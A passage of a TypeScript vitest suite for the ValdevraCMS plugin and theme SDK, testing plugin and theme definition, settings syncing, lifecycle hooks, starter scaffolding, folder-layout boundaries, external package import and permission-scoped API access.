import { test } from 'vitest';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { z } from '@/src/valdevra/zodCompat';
import {
  API_VERSION,
  MANDATORY_EXTENSION_NOTICE,
  MANDATORY_THEME_SLOTS,
  PLUGIN_JOBS_DEFAULT_CONCURRENCY,
  PLUGIN_JOBS_MAX_QUEUED,
  PLUGIN_SCHEDULER_MAX_TIMERS,
  PLUGIN_STORAGE_MAX_BYTES,
  STANDARD_CSS_TOKENS,
  STANDARD_ERROR_CODES_DOCS,
  STANDARD_PLUGIN_API_DOCS,
  STANDARD_PLUGIN_STRUCTURE,
  STANDARD_THEME_PROPS_DOCS,
  STANDARD_THEME_STRUCTURE,
  SUPPORTED_LOCALES,
  VALDEVRA_ERROR_CODES,
  VALDEVRA_SDK_TYPE_CONTRACTS,
  ValdevraError,
  ValdevraValidationError,
  auditPluginSourceCode,
  safeParseSettingsSchema,
  auditThemeTokens,
  buildCatalogRegistrationSnippet,
  buildCompleteSdkHandbookMarkdown,
  buildExternalBuilderPromptMarkdown,
  buildExternalPluginPackageJsonSchema,
  buildExternalThemePackageJsonSchema,
  buildFolderStructureSpecMarkdown,
  buildGithubActionsCiWorkflow,
  buildMandatoryComplianceNoticeMarkdown,
  buildPluginIntegrationGuideMarkdown,
  buildSdkLlmsTxt,
  buildSdkOpenApiSpec,
  buildSingleFileExternalPluginSnippet,
  buildSingleFileExternalThemeSnippet,
  buildThemeIntegrationGuideMarkdown,
  buildValdevraThemeFromPackage,
  certifyExternalExtension,
  computePackageIntegrity,
  computeReadingTime,
  createMockPluginAPI,
  createRateLimiter,
  createScopedTaskQueue,
  createStarterExternalPluginPackage,
  createStarterExternalThemePackage,
  createZipArchive,
  hasCoreBoundaryViolation,
  definePluginManifest,
  definePluginSettings,
  defineThemeCustomizer,
  defineThemeManifest,
  defineTypedHook,
  defineTypedService,
  defineTypedStorageKey,
  defineValdevraPlugin,
  defineValdevraTheme,
  escapeHtml,
  extractPlainTextFromBlocks,
  extractZipArchive,
  formatExtensionBundleAsText,
  formatThemeTokensCssBlock,
  generateStarterPluginFiles,
  generateStarterThemeFiles,
  getContrastRatio,
  isSafeExternalApiUrl,
  isUrlAllowedByExternalApis,
  scanPayloadSecurity,
  verifyExtensionBeforeInstall,
  isSafeCssValue,
  isSemVerCompatible,
  parseExternalExtensionPackage,
  resolvePluginLoadOrder,
  resolvePluginStarterPermissions,
  sanitizeArchiveEntryPath,
  signExtensionPackage,
  signWebhookPayload,
  slugify,
  testValdevraPlugin,
  themeTokensToCssVars,
  timingSafeEqualHex,
  validateExtensionFolderFiles,
  validateExternalPlugin,
  validateExternalTheme,
  verifyExtensionPackageSignature,
  verifyPackageIntegrity,
  verifyWebhookSignature,
  withRetry,
  ValdevraPermissionError,
  type ValdevraPluginAPI,
  type ValdevraThemeTemplates,
} from '@cmsvaldevra/sdk';
import { ValdevraKernel } from '../kernel';
import { discoverWorkspaceExtensions } from '../discovery';
import {
  createSeedState,
  MemoryDataAdapter,
  migrateLegacyBackupPayload,
  migratePersistedState,
} from '../storage/adapter';
import { checkPluginCompliance, checkThemeCompliance } from '../compliance';
import { valdevraEditorialProTheme } from '@/src/themes/valdevra-editorial-pro';
import {
  buildPluginSettingsSections,
  buildThemeSettingsSections,
} from '@/src/components/admin/extensionSettingsSections';
import { inspectZodObject } from '@/src/components/admin/SchemaForm';

function walkDir(dirPath: string): string[] {
  const results: string[] = [];
  if (!fs.existsSync(dirPath)) return results;
  for (const entry of fs.readdirSync(dirPath, { withFileTypes: true })) {
    const full = path.join(dirPath, entry.name);
    if (entry.isDirectory()) {
      results.push(...walkDir(full));
    } else if (/\.(ts|tsx|js|jsx)$/.test(entry.name)) {
      results.push(full);
    }
  }
  return results;
}

const EmptyComp = () => null;
const dummyTemplates: ValdevraThemeTemplates = {
  Shell: EmptyComp,
  Home: EmptyComp,
  Single: EmptyComp,
  Page: EmptyComp,
  Archive: EmptyComp,
  Search: EmptyComp,
  NotFound: EmptyComp,
};

test('defineValdevraPlugin automatically binds API_VERSION, registers & syncs settings, hooks, slots, services, commands, and disposes cleanly', async () => {
  const settingsSchema = z.object({
    label: z.string().min(1),
    count: z.number().int().min(1),
  });

  let observedLabel = '';
  const plugin = defineValdevraPlugin<z.infer<typeof settingsSchema>>({
    manifest: {
      id: 'valdevra-std-test-plugin',
      name: 'Standard API Test Plugin',
      version: '1.0.0',
      author: 'SDK QA',
      description: 'Verifies defineValdevraPlugin contract and automatic disposal.',
      permissions: [
        'services:register',
        'services:consume',
        'ui:slots',
        'hooks:read',
        'commands:register',
        'settings:read',
        'settings:write',
      ],
    },
    settings: {
      title: 'Standard Test Settings',
      schema: settingsSchema,
      defaults: { label: 'Initial', count: 2 },
    },
    services: (_api, ctx) => ({
      'std:ping': {
        ping: () => `${ctx.getSettings().label}:${ctx.getSettings().count}`,
      },
    }),
    slots: (_api, ctx) => [
      {
        slotName: 'frontend.footer',
        Component: () => {
          observedLabel = ctx.getSettings().label;
          return null;
        },
      },
    ],
    commands: (_api, ctx) => [
      {
        id: 'std-test-cmd',
        label: 'Run Standard Test Command',
        action: () => {
          observedLabel = ctx.getSettings().label;
        },
      },
    ],
    hooks: (_api, ctx) => ({
      filters: [
        {
          hook: 'frontend:renderMeta',
          handler: (rawMeta) => {
            const meta = rawMeta as { title: string; description: string; tags: { name: string; content: string }[] };
            return { ...meta, title: `${meta.title} [${ctx.getSettings().label}]` };
          },
        },
      ],
    }),
  });

  assert.equal(plugin.manifest.apiVersion, API_VERSION);
  assert.ok(plugin.settingsConfig);
  assert.equal(plugin.settingsConfig.id, 'valdevra-std-test-plugin');

  const theme = defineValdevraTheme({
    manifest: {
      id: 'valdevra-std-dummy-theme',
      name: 'Standard Dummy Theme',
      version: '1.0.0',
      author: 'SDK QA',
      description: 'Dummy theme for plugin lifecycle verification',
      supports: { darkMode: false },
    },
    tokens: {
      colors: {
        background: '#fff',
        surface: '#f8fafc',
        surfaceMuted: '#f1f5f9',
        text: '#0f172a',
        textMuted: '#64748b',
        border: '#e2e8f0',
        accent: '#1d4ed8',
        accentText: '#fff',
      },
      typography: {
        displayFont: 'sans-serif',
        bodyFont: 'sans-serif',
        monoFont: 'monospace',
      },
      spacing: { containerMax: '1200px', sectionGap: '2rem' },
      radii: { card: '0.5rem', button: '0.375rem' },
    },
    customizer: {
      schema: z.object({ accentColor: z.string() }),
      defaults: { accentColor: '#1d4ed8' },
    },
    templates: dummyTemplates,
  });

  let consumedService: { ping: () => string } | undefined;
  const consumerPlugin = defineValdevraPlugin({
    manifest: {
      id: 'valdevra-std-consumer-plugin',
      name: 'Standard Consumer Plugin',
      version: '1.0.0',
      author: 'SDK QA',
      description: 'Reads service from std-test-plugin via api.services.get.',
      permissions: ['services:consume'],
    },
    onActivate(api) {
      consumedService = api.services.get<{ ping: () => string }>('std:ping');
    },
  });

  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  kernel.registerTheme(theme);
  kernel.registerPlugin(plugin);
  kernel.registerPlugin(consumerPlugin);
  await kernel.boot();
  await kernel.activatePlugin(plugin.manifest.id);
  await kernel.activatePlugin(consumerPlugin.manifest.id);

  assert.equal(checkPluginCompliance(plugin, new Set(kernel.getSnapshot().registeredPluginIds)).valid, true);
  assert.ok(kernel.disposal.getCount(plugin.manifest.id) >= 4);
  assert.equal(kernel.listRegisteredServices().some((s) => s.key === 'std:ping'), true);
  assert.ok(consumedService);
  assert.equal(consumedService.ping(), 'Initial:2');

  await kernel.updatePluginSettings(plugin.manifest.id, { label: 'Updated', count: 5 });
  assert.equal(consumedService.ping(), 'Updated:5');

  const cmd = kernel
    .getSnapshot()
    .commands.find((c) => c.id === 'std-test-cmd' && c.registeredBy === 'valdevra-std-test-plugin');
  assert.ok(cmd);
  cmd.action();
  assert.equal(observedLabel, 'Updated');

  await kernel.deactivatePlugin(plugin.manifest.id);
  assert.equal(kernel.disposal.getCount(plugin.manifest.id), 0);
  assert.equal(kernel.listRegisteredServices().some((s) => s.key === 'std:ping'), false);
  assert.equal(
    kernel.getSnapshot().commands.some((c) => c.id === 'std-test-cmd' && c.registeredBy === 'valdevra-std-test-plugin'),
    false
  );
});

test('defineValdevraTheme auto-populates API_VERSION and all 6 mandatory widgetAreas and passes compliance', () => {
  const customizerSchema = z.object({
    accentColor: z.string(),
    showSidebar: z.boolean(),
  });

  const theme = defineValdevraTheme({
    manifest: {
      id: 'valdevra-std-theme',
      name: 'Standard Factory Theme',
      version: '1.2.0',
      author: 'Studio Valdevra',
      description: 'Validates defineValdevraTheme defaults and slot normalization.',
      supports: {
        darkMode: true,
        widgetAreas: ['frontend.sidebar'],
      },
    },
    tokens: {
      colors: {
        background: '#fff',
        surface: '#f8fafc',
        surfaceMuted: '#f1f5f9',
        text: '#0f172a',
        textMuted: '#64748b',
        border: '#e2e8f0',
        accent: '#1e3a8a',
        accentText: '#fff',
      },
      typography: {
        displayFont: 'serif',
        bodyFont: 'sans-serif',
        monoFont: 'monospace',
      },
      spacing: { containerMax: '1200px', sectionGap: '2.5rem' },
      radii: { card: '0.5rem', button: '0.375rem' },
    },
    customizer: {
      schema: customizerSchema,
      defaults: { accentColor: '#1e3a8a', showSidebar: true },
    },
    templates: dummyTemplates,
  });

  assert.equal(theme.manifest.apiVersion, API_VERSION);
  assert.deepEqual(theme.manifest.supports.menus, ['primary', 'footer']);
  for (const slot of MANDATORY_THEME_SLOTS) {
    assert.ok(theme.manifest.supports.widgetAreas.includes(slot), `Missing slot ${slot}`);
  }

  const report = checkThemeCompliance(theme);
  assert.equal(report.valid, true, JSON.stringify(report.items));
  assert.ok(report.items.some((item) => item.id === 'theme-slots' && item.status === 'pass'));
});

test('generateStarterPluginFiles and generateStarterThemeFiles emit canonical folder structures bound to @cmsvaldevra/sdk', () => {
  assert.ok(STANDARD_PLUGIN_STRUCTURE.some((entry) => entry.path === 'src/plugins/<plugin-id>/index.tsx'));
  assert.ok(STANDARD_THEME_STRUCTURE.some((entry) => entry.path === 'src/themes/<theme-id>/index.tsx'));

  const pluginFiles = generateStarterPluginFiles({
    id: 'Acme Analytics Plus',
    name: 'Acme Analytics Plus',
    author: 'Acme Team',
  });
  assert.deepEqual(
    pluginFiles.map((f) => f.path),
    [
      'src/plugins/acme-analytics-plus/manifest.ts',
      'src/plugins/acme-analytics-plus/settings.ts',
      'src/plugins/acme-analytics-plus/components/NoticeSlot.tsx',
      'src/plugins/acme-analytics-plus/index.tsx',
    ]
  );
  assert.ok(pluginFiles.every((f) => !f.content.includes('@/src/core')));
  assert.ok(pluginFiles.some((f) => f.content.includes('defineValdevraPlugin')));

  const themeFiles = generateStarterThemeFiles({
    id: 'Nordic Gallery Pro',
    name: 'Nordic Gallery Pro',
    author: 'Studio Valdevra',
  });
  assert.deepEqual(
    themeFiles.map((f) => f.path),
    [
      'src/themes/nordic-gallery-pro/manifest.ts',
      'src/themes/nordic-gallery-pro/tokens.ts',
      'src/themes/nordic-gallery-pro/customizer.ts',
      'src/themes/nordic-gallery-pro/components/ThemePartials.tsx',
      'src/themes/nordic-gallery-pro/templates/index.tsx',
      'src/themes/nordic-gallery-pro/index.tsx',
    ]
  );
  assert.ok(themeFiles.every((f) => !f.content.includes('@/src/core')));
  assert.ok(themeFiles.some((f) => f.content.includes('defineValdevraTheme')));
});

test('Architectural boundary & folder layout: all src/plugins/* and src/themes/* follow canonical layout and never import src/core', () => {
  const rootDir = path.resolve(__dirname, '../../..');
  const pluginsDir = path.join(rootDir, 'src', 'plugins');
  const themesDir = path.join(rootDir, 'src', 'themes');

  const pluginDirs = fs
    .readdirSync(pluginsDir, { withFileTypes: true })
    .filter((d) => d.isDirectory())
    .map((d) => d.name);

  assert.equal(pluginDirs.length, 48, `Expected 48 standardized plugin folders, found ${pluginDirs.length}`);
  for (const dir of pluginDirs) {
    const base = path.join(pluginsDir, dir);
    assert.ok(fs.existsSync(path.join(base, 'manifest.ts')), `Missing manifest.ts in src/plugins/${dir}`);
    assert.ok(fs.existsSync(path.join(base, 'settings.ts')), `Missing settings.ts in src/plugins/${dir}`);
    assert.ok(fs.existsSync(path.join(base, 'index.tsx')), `Missing index.tsx in src/plugins/${dir}`);
  }

  const themeDirs = fs
    .readdirSync(themesDir, { withFileTypes: true })
    .filter((d) => d.isDirectory() && d.name !== 'shared')
    .map((d) => d.name);

  assert.equal(themeDirs.length, 13, `Expected 13 standardized theme folders, found ${themeDirs.length}`);
  for (const dir of themeDirs) {
    const base = path.join(themesDir, dir);
    assert.ok(fs.existsSync(path.join(base, 'manifest.ts')), `Missing manifest.ts in src/themes/${dir}`);
    assert.ok(fs.existsSync(path.join(base, 'tokens.ts')), `Missing tokens.ts in src/themes/${dir}`);
    assert.ok(fs.existsSync(path.join(base, 'customizer.ts')), `Missing customizer.ts in src/themes/${dir}`);
    assert.ok(
      fs.existsSync(path.join(base, 'templates', 'index.tsx')),
      `Missing templates/index.tsx in src/themes/${dir}`
    );
    assert.ok(fs.existsSync(path.join(base, 'index.tsx')), `Missing index.tsx in src/themes/${dir}`);
  }

  const allExtensionFiles = [...walkDir(pluginsDir), ...walkDir(themesDir)];
  assert.ok(allExtensionFiles.length > 0);

  for (const file of allExtensionFiles) {
    const content = fs.readFileSync(file, 'utf8');
    const rel = path.relative(rootDir, file).replace(/\\/g, '/');
    const parts = rel.split('/');
    const extRel = parts.slice(3).join('/');
    assert.equal(
      hasCoreBoundaryViolation(content, extRel),
      false,
      `Extension file ${rel} must not import directly from src/core, src/modules, or @valdevra/core; use @cmsvaldevra/sdk`
    );
  }
});

test('Pro SDK builders, validators, multi-feature scaffolders, and kernel.registerExternalPlugin/Theme work seamlessly', async () => {
  const manifest = definePluginManifest({
    id: 'ext-pro-demo',
    name: 'External Pro Demo',
    version: '1.0.0',
    author: 'External Partner',
    description: 'External plugin validating Pro builder and registration path.',
    permissions: resolvePluginStarterPermissions({
      id: 'ext-pro-demo',
      name: 'External Pro Demo',
      includeSettings: true,
      includeSlot: true,
      includeAdminRoute: true,
      includeBlock: true,
      includeService: true,
      includeHooks: true,
    }),
  });
  assert.equal(manifest.apiVersion, API_VERSION);
  assert.ok(manifest.permissions.includes('routes:admin'));
  assert.ok(manifest.permissions.includes('editor:blocks'));
  assert.ok(manifest.permissions.includes('services:register'));

  const settingsCfg = definePluginSettings({
    id: manifest.id,
    title: 'External Pro Settings',
    schema: z.object({ enabledBadge: z.boolean(), badgeText: z.string().min(1) }),
    defaults: { enabledBadge: true, badgeText: 'Ready' },
  });

  const externalPlugin = defineValdevraPlugin({
    manifest,
    settings: settingsCfg,
    services: (_api, ctx) => ({
      'ext-pro:svc': { getBadge: () => ctx.getSettings().badgeText },
    }),
  });
  assert.equal(validateExternalPlugin(externalPlugin).valid, true);

  const themeManifest = defineThemeManifest({
    id: 'ext-pro-theme',
    name: 'External Pro Theme',
    version: '1.0.0',
    author: 'Theme Partner',
    description: 'External theme validating defineThemeManifest and registerExternalTheme.',
    supports: { darkMode: true },
  });
  const themeCustomizer = defineThemeCustomizer({
    schema: z.object({ accentColor: z.string() }),
    defaults: { accentColor: '#38BDF8' },
  });
  const externalTheme = defineValdevraTheme({
    manifest: themeManifest,
    tokens: {
      colors: {
        background: '#0F172A',
        surface: '#1E293B',
        surfaceMuted: '#0B1220',
        text: '#F8FAFC',
        textMuted: '#94A3B8',
        border: '#334155',
        accent: '#38BDF8',
        accentText: '#0F172A',
      },
      typography: { displayFont: 'sans-serif', bodyFont: 'sans-serif', monoFont: 'monospace' },
      spacing: { containerMax: '1200px', sectionGap: '2rem' },
      radii: { card: '0.5rem', button: '0.375rem' },
    },
    customizer: themeCustomizer,
    templates: dummyTemplates,
  });
  assert.equal(validateExternalTheme(externalTheme).valid, true);

  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  await kernel.boot();

  const pluginRegistered = await kernel.registerExternalPlugin(externalPlugin, {
    category: 'External',
    tags: ['external', 'pro'],
    autoAddToAccount: true,
    autoActivate: true,
  });
  assert.equal(pluginRegistered, true);
  assert.ok(kernel.getSnapshot().enabledPlugins.includes('ext-pro-demo'));
  assert.ok(kernel.getPluginCatalog().some((p) => p.id === 'ext-pro-demo' && Boolean(p.settingsConfig)));

  const themeRegistered = await kernel.registerExternalTheme(externalTheme, {
    category: 'Custom',
    tags: ['external'],
    autoAddToAccount: true,
    autoActivate: true,
  });
  assert.equal(themeRegistered, true);
  assert.equal(kernel.getSnapshot().activeThemeId, 'ext-pro-theme');
  assert.ok(kernel.getThemeCatalog().some((t) => t.id === 'ext-pro-theme'));

  // Verify full Pro multi-feature scaffold generation + bundle formatting + CSS/API docs
  const proPluginFiles = generateStarterPluginFiles({
    id: 'ext-pro-demo',
    name: 'External Pro Demo',
    author: 'External Partner',
    includeSettings: true,
    includeSlot: true,
    includeAdminRoute: true,
    includeBlock: true,
    includeService: true,
    includeHooks: true,
    includeTypes: true,
    includeReadme: true,
  });
  assert.deepEqual(
    proPluginFiles.map((f) => f.path),
    [
      'src/plugins/ext-pro-demo/manifest.ts',
      'src/plugins/ext-pro-demo/types.ts',
      'src/plugins/ext-pro-demo/settings.ts',
      'src/plugins/ext-pro-demo/services.ts',
      'src/plugins/ext-pro-demo/hooks.ts',
      'src/plugins/ext-pro-demo/components/NoticeSlot.tsx',
      'src/plugins/ext-pro-demo/index.tsx',
      'src/plugins/ext-pro-demo/README.md',
    ]
  );

  const proThemeFiles = generateStarterThemeFiles({
    id: 'ext-pro-theme',
    name: 'External Pro Theme',
    author: 'Theme Partner',
    includePartials: true,
    includeReadme: true,
  });
  assert.deepEqual(
    proThemeFiles.map((f) => f.path),
    [
      'src/themes/ext-pro-theme/manifest.ts',
      'src/themes/ext-pro-theme/tokens.ts',
      'src/themes/ext-pro-theme/customizer.ts',
      'src/themes/ext-pro-theme/components/ThemePartials.tsx',
      'src/themes/ext-pro-theme/templates/index.tsx',
      'src/themes/ext-pro-theme/index.tsx',
      'src/themes/ext-pro-theme/README.md',
    ]
  );

  const singlePlugin = buildSingleFileExternalPluginSnippet({ id: 'ext-pro-demo', name: 'External Pro Demo' });
  assert.ok(singlePlugin.includes('window.ValdevraCMS?.registerExternalPlugin'));
  const singleTheme = buildSingleFileExternalThemeSnippet({ id: 'ext-pro-theme', name: 'External Pro Theme' });
  assert.ok(singleTheme.includes('window.ValdevraCMS?.registerExternalTheme'));
  assert.ok(singleTheme.includes('defineValdevraTheme'));

  const catalogSnippet = buildCatalogRegistrationSnippet('plugin', { id: 'ext-pro-demo', name: 'External Pro Demo' });
  assert.ok(catalogSnippet.includes('PLUGIN_CATALOG_DATABASE'));
  assert.ok(catalogSnippet.includes('window.ValdevraCMS'));

  const bundle = formatExtensionBundleAsText(proPluginFiles);
  assert.ok(bundle.includes('FILE: src/plugins/ext-pro-demo/services.ts'));
  assert.equal(STANDARD_CSS_TOKENS.length, 15);
  assert.equal(STANDARD_PLUGIN_API_DOCS.length, 28);
  assert.ok(STANDARD_THEME_PROPS_DOCS.length >= 16);
  assert.equal(STANDARD_ERROR_CODES_DOCS.length, 18);

  assert.ok(VALDEVRA_SDK_TYPE_CONTRACTS.includes('export interface ValdevraPlugin'));
  assert.ok(VALDEVRA_SDK_TYPE_CONTRACTS.includes('export interface ValdevraPluginAPI'));
  assert.ok(VALDEVRA_SDK_TYPE_CONTRACTS.includes('export interface ValdevraTheme'));
  assert.ok(VALDEVRA_SDK_TYPE_CONTRACTS.includes('export interface ValdevraThemeTemplateProps'));

  const handbook = buildCompleteSdkHandbookMarkdown();
  assert.ok(handbook.includes('ValdevraCMS Pro External Developer SDK Handbook'));
  assert.ok(handbook.includes('## 1. Architectural Rules'));
  assert.ok(handbook.includes('## 2. Standard Plugin Folder Layout'));
  assert.ok(handbook.includes('## 3. Standard Theme Folder Layout'));
  assert.ok(handbook.includes('## 4. Complete TypeScript Contracts'));
  assert.ok(handbook.includes(`## 5. ValdevraPluginAPI Reference (${STANDARD_PLUGIN_API_DOCS.length} Endpoints)`));
  assert.ok(handbook.includes('## 6. Scoped Theme CSS Variables'));
  assert.ok(handbook.includes('## 7. Zero-Edit Auto-Discovery, Portable Packages & Runtime Registration'));
  assert.ok(handbook.includes('## 8. Standard Error Codes'));
});

test('Workspace auto-discovery scanner audits all plugin & theme folders and portable .valdevra.json packages persist cleanly across kernel restarts', async () => {
  const rootDir = path.resolve(__dirname, '../../..');
  const report = discoverWorkspaceExtensions(rootDir);
  assert.equal(report.summary.totalPlugins, 48);
  assert.equal(report.summary.compliantPlugins, 48);
  assert.equal(report.summary.totalThemes, 13);
  assert.equal(report.summary.compliantThemes, 13);
  assert.equal(report.summary.duplicateIdCount, 0);
  assert.deepEqual(report.duplicateIds, []);
  assert.ok(
    report.plugins.every(
      (p) =>
        p.isolated &&
        p.siblingIsolated &&
        p.semverValid &&
        !p.duplicateId &&
        p.apiCompatible &&
        p.hasDefaultExport &&
        p.folderIdMatchesManifest
    )
  );
  assert.ok(
    report.themes.every(
      (t) =>
        t.isolated &&
        t.siblingIsolated &&
        t.semverValid &&
        !t.duplicateId &&
        t.apiCompatible &&
        t.hasDefaultExport &&
        t.folderIdMatchesManifest
    )
  );

  // Verify permission enforcement on external packages
  const badPkg = createStarterExternalPluginPackage({
    id: 'bad-perm-pkg',
    name: 'Bad Perm Package',
  });
  badPkg.manifest.permissions = [];
  const badParsed = parseExternalExtensionPackage(badPkg);
  assert.equal(badParsed.valid, false);

  const adapter = new MemoryDataAdapter(createSeedState());
  const kernel1 = new ValdevraKernel({ adapter, disableBroadcast: true });
  await kernel1.boot();

  const pluginPkg = createStarterExternalPluginPackage({
    id: 'portable-partner-plugin',
    name: 'Portable Partner Plugin',
    author: 'External QA',
  });
  const importPluginRes = await kernel1.importExternalPackage(JSON.stringify(pluginPkg), {
    autoAddToAccount: true,
    autoActivate: true,
  });
  assert.equal(importPluginRes.ok, true);
  assert.ok(kernel1.getSnapshot().externalPluginPackageIds.includes('portable-partner-plugin'));
  assert.ok(kernel1.getSnapshot().enabledPlugins.includes('portable-partner-plugin'));

  const themePkg = createStarterExternalThemePackage({
    id: 'portable-partner-theme',
    name: 'Portable Partner Theme',
    author: 'Theme QA',
    darkMode: true,
  });
  const importThemeRes = await kernel1.importExternalPackage(themePkg, {
    autoAddToAccount: true,
    autoActivate: true,
  });
  assert.equal(importThemeRes.ok, true);
  assert.ok(kernel1.getSnapshot().externalThemePackageIds.includes('portable-partner-theme'));
  assert.equal(kernel1.getSnapshot().activeThemeId, 'portable-partner-theme');

  // Re-boot a brand new kernel instance reading only from persisted adapter state
  const kernel2 = new ValdevraKernel({ adapter, disableBroadcast: true });
  kernel2.registerTheme(valdevraEditorialProTheme);
  await kernel2.boot();
  assert.ok(kernel2.getSnapshot().enabledPlugins.includes('portable-partner-plugin'));
  assert.equal(kernel2.getSnapshot().activeThemeId, 'portable-partner-theme');
  assert.ok(kernel2.listRegisteredServices().some((s) => s.key === 'portable-partner-plugin:service'));
  assert.equal(checkThemeCompliance(kernel2.getActiveTheme()).valid, true);

  // Clean removal restores core fallback theme and purges package
  const removedTheme = await kernel2.removeExternalPackage('theme', 'portable-partner-theme');
  assert.equal(removedTheme, true);
  assert.equal(kernel2.getSnapshot().activeThemeId, 'valdevra-editorial-pro');
  const removedPlugin = await kernel2.removeExternalPackage('plugin', 'portable-partner-plugin');
  assert.equal(removedPlugin, true);
  assert.equal(kernel2.getSnapshot().enabledPlugins.includes('portable-partner-plugin'), false);
});

test('Kernel executes plugin lifecycle callbacks (onInstall, onUpdate, onDeactivate, onUninstall) and emits standard lifecycle hooks', async () => {
  const events: string[] = [];
  const adapter = new MemoryDataAdapter(createSeedState());
  const kernel = new ValdevraKernel({ adapter, disableBroadcast: true });

  const listenerPlugin = defineValdevraPlugin({
    manifest: {
      id: 'hook-audit-observer',
      name: 'Hook Audit Observer',
      version: '1.0.0',
      author: 'QA',
      description: 'Observes kernel lifecycle action hooks.',
      permissions: ['hooks:read'],
    },
    hooks: (_api) => {
      const hookNames = [
        'kernel:booted',
        'plugin:activated',
        'plugin:updated',
        'plugin:deactivated',
        'theme:switched',
        'content:afterDelete',
      ];
      return {
        actions: hookNames.map((hook) => ({
          hook,
          handler: () => {
            events.push(`hook:${hook}`);
          },
        })),
      };
    },
  });

  const makeTargetV1 = () =>
    defineValdevraPlugin({
      manifest: {
        id: 'lifecycle-target',
        name: 'Lifecycle Target',
        version: '1.0.0',
        author: 'QA',
        description: 'Tests install, update, deactivate, uninstall.',
        permissions: ['storage:read', 'storage:write'],
      },
      onInstall() {
        events.push('onInstall:1.0.0');
      },
      onActivate() {
        events.push('onActivate:1.0.0');
      },
      onUpdate(_api, prevVersion) {
        events.push(`onUpdate:${prevVersion}->1.0.0`);
      },
      onDeactivate() {
        events.push('onDeactivate:1.0.0');
      },
      onUninstall() {
        events.push('onUninstall');
      },
    });

  kernel.registerTheme(valdevraEditorialProTheme);
  kernel.registerCatalogTheme({
    id: valdevraEditorialProTheme.manifest.id,
    theme: valdevraEditorialProTheme,
    category: 'Editorial',
    tags: ['editorial'],
  });
  kernel.registerPlugin(listenerPlugin);
  const v1 = makeTargetV1();
  kernel.registerPlugin(v1);
  kernel.registerCatalogPlugin({ id: v1.manifest.id, plugin: v1, category: 'Utility', tags: ['test'] });

  await kernel.boot();
  await kernel.activatePlugin('hook-audit-observer');
  await kernel.activatePlugin('lifecycle-target');

  assert.ok(events.includes('onInstall:1.0.0'));
  assert.ok(events.includes('onActivate:1.0.0'));
  assert.ok(events.includes('hook:plugin:activated'));

  await kernel.deactivatePlugin('lifecycle-target');
  assert.ok(events.includes('onDeactivate:1.0.0'));
  assert.ok(events.includes('hook:plugin:deactivated'));

  // Upgrade to v2.0.0 and re-activate to trigger onUpdate(api, '1.0.0')
  const v2 = defineValdevraPlugin({
    manifest: {
      id: 'lifecycle-target',
      name: 'Lifecycle Target',
      version: '2.0.0',
      author: 'QA',
      description: 'Upgraded v2 lifecycle target.',
      permissions: ['storage:read', 'storage:write'],
    },
    onInstall() {
      events.push('onInstall:should-not-fire');
    },
    onUpdate(_api, prevVersion) {
      events.push(`onUpdate:${prevVersion}->2.0.0`);
    },
    onUninstall() {
      events.push('onUninstall:v2');
    },
  });
  kernel.registerPlugin(v2);
  await kernel.activatePlugin('lifecycle-target');
  assert.ok(events.includes('onUpdate:1.0.0->2.0.0'));
  assert.ok(events.includes('hook:plugin:updated'));
  assert.equal(events.includes('onInstall:should-not-fire'), false);

  await kernel.switchTheme('valdevra-editorial-pro');
  assert.ok(events.includes('hook:theme:switched'));

  const audit = kernel.runCatalogComplianceAudit();
  assert.equal(audit.allValid, true);
  assert.ok(audit.plugins.length >= 1);
  assert.ok(audit.themes.length >= 1);

  await kernel.removePluginFromAccount('lifecycle-target');
  assert.ok(events.includes('onUninstall:v2'));
});

test('Expanded Pro SDK methods enforce permissions and support content, settings, auth, and versioned storage migration', async () => {
  const adapter = new MemoryDataAdapter(createSeedState());
  const kernel = new ValdevraKernel({ adapter, disableBroadcast: true });
  kernel.registerTheme(valdevraEditorialProTheme);

  let fullApiRef: any = null;
  let restrictedApiRef: any = null;

  const fullPlugin = defineValdevraPlugin({
    manifest: {
      id: 'pro-bridge-full',
      name: 'Pro Bridge Full',
      version: '1.0.0',
      author: 'QA',
      description: 'Has full permissions to exercise expanded Pro SDK.',
      permissions: [
        'content:read',
        'content:write',
        'content:schema',
        'settings:read',
        'auth:read',
        'storage:read',
        'storage:write',
      ],
    },
    onActivate(api) {
      api.content.registerContentType({
        id: 'article',
        name: 'Articles',
        singularName: 'Article',
        slugPrefix: 'articles',
        fields: [{ key: 'summary', label: 'Summary', type: 'text' }],
      });
      fullApiRef = api;
    },
  });

  const restrictedPlugin = defineValdevraPlugin({
    manifest: {
      id: 'pro-bridge-restricted',
      name: 'Pro Bridge Restricted',
      version: '1.0.0',
      author: 'QA',
      description: 'Missing write and auth:read permissions.',
      permissions: ['content:read', 'storage:read'],
    },
    onActivate(api) {
      restrictedApiRef = api;
    },
  });

  kernel.registerPlugin(fullPlugin);
  kernel.registerPlugin(restrictedPlugin);
  await kernel.boot();
  await kernel.activatePlugin('pro-bridge-full');
  await kernel.activatePlugin('pro-bridge-restricted');

  assert.ok(fullApiRef && restrictedApiRef);

  // Content types & entry create/delete
  const types = fullApiRef.content.listContentTypes();
  assert.ok(Array.isArray(types) && types.some((t: { id: string }) => t.id === 'article'));
  const created = await fullApiRef.content.save({
    typeId: 'post',
    title: 'Temporary SDK Post',
    slug: 'sdk-temp-delete-post',
    status: 'draft',
    authorId: 'user-admin',
    blocks: [{ id: 'b-1', type: 'core/paragraph', props: { text: 'Hello SDK' } }],
  });
  assert.ok(await fullApiRef.content.getById(created.id));
  await fullApiRef.content.delete(created.id);
  assert.equal(await fullApiRef.content.getById(created.id), null);

  // Starter scaffolding with includeAssets: true emits canonical asset manifests
  const withPluginAssets = generateStarterPluginFiles({
    id: 'asset-demo-plugin',
    name: 'Asset Demo Plugin',
    includeAssets: true,
  });
  assert.ok(withPluginAssets.some((f) => f.path === 'src/plugins/asset-demo-plugin/assets/meta.json'));
  const withThemeAssets = generateStarterThemeFiles({
    id: 'asset-demo-theme',
    name: 'Asset Demo Theme',
    includeAssets: true,
  });
  assert.ok(withThemeAssets.some((f) => f.path === 'src/themes/asset-demo-theme/assets/theme-assets.json'));

  // TypeScript SDK contracts stay synced with expanded Pro API surface
  for (const token of [
    'listContentTypes',
    'getSiteSettings',
    'getThemeConfig',
    'getSchemaVersion',
    'getCurrentRole',
    'getRoles',
    'listUsers',
    'onUpdate',
    'auth:read',
  ]) {
